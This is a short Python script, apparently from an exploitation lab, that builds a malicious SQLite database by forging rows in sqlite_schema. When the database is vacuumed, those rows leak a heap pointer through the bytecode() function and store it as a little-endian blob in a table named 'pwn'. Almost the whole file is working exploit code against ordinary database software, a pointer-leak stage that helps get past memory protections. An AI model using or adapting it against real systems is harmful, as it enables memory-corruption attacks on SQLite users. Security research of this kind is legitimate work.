#!/usr/bin/env python3
"""Lab: runtime heap leak + SQL-side blob construction inside VACUUM via forged schema rows.
Rows (executed by VACUUM pass 1 in rowid order, DDL/DML starting with CRE/INS):
  A: CREATE TABLE pl(x)                       (in vacuum_db)
  B: INSERT INTO pl SELECT <le pointer blob> FROM bytecode('SELECT rowid FROM ft') ...
  C: CREATE TABLE pwn AS SELECT hex(x) AS h FROM pl
Views pl/pwn in main keep VACUUM pass-3 copy happy (0 / 1 rows).
"""
import sys, os, sqlite3
import gen_two as GT
DB = sys.argv[1] if len(sys.argv) > 1 else "/tmp/xzone-write/leak_dml.db"
CLI = "/tmp/xzone-write/sqlite3_354"
if os.path.exists(DB): os.remove(DB)
GT.make_table(DB, "ft", 3, CLI)
con = sqlite3.connect(DB)
con.execute("CREATE VIEW pl AS SELECT NULL AS x WHERE 0")
con.execute("CREATE VIEW pwn AS SELECT 1 AS z")
con.execute("PRAGMA writable_schema=ON")
mx = con.execute("SELECT max(rowid) FROM sqlite_schema").fetchone()[0]
q_leak = "SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'"
rows = [
 ("table","pl","pl",2,"CREATE TABLE pl(x)"),
 ("table","leakrow","leakrow",2,
  "INSERT INTO pl SELECT unhex(substr(h,15,2)||substr(h,13,2)||substr(h,11,2)||substr(h,9,2)||"
  "substr(h,7,2)||substr(h,5,2)||substr(h,3,2)||substr(h,1,2)) FROM ("
  "SELECT substr('0000000000000000'||substr(p4,6),-16) AS h FROM ("+q_leak+"))"),
 ("table","pwn","pwn",2,"CREATE TABLE pwn AS SELECT hex(x) AS h FROM pl"),
]
for i,(t,n,tb,rp,sql) in enumerate(rows):
    con.execute("INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(?,?,?,?,?,?)",
                (mx+1+i, t,n,tb,rp,sql))
con.commit(); con.close()
print("built", DB)
